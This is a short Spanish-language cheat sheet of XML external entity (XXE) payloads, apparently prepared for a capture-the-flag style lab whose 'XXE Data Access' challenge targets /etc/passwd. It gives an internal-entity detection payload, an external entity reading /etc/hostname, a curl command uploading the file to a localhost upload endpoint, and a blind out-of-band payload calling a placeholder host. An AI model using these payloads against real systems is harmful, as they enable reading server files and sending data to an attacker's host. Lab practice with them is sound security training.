# Payloads — xxe

## 1. Entidad interna (detección)
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY t "xxe-marker-123">]>
<r>&t;</r>
```

## 2. Entidad externa (impacto mínimo)
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY t SYSTEM "file:///etc/hostname">]>
<r>&t;</r>
```
El reto "XXE Data Access" busca el contenido de `/etc/passwd`; úsalo solo en el lab.

```bash
curl -s http://localhost:3000/file-upload -F 'file=@poc.xml;type=text/xml'
```
**Éxito:** el error 410 contiene el marcador o el contenido del archivo.

## 3. Ciego
```xml
<!DOCTYPE r [<!ENTITY % x SYSTEM "http://OOB_HOST/xxe"> %x;]>
```

Fuentes: PortSwigger XXE, PayloadsAllTheThings (XXE Injection).
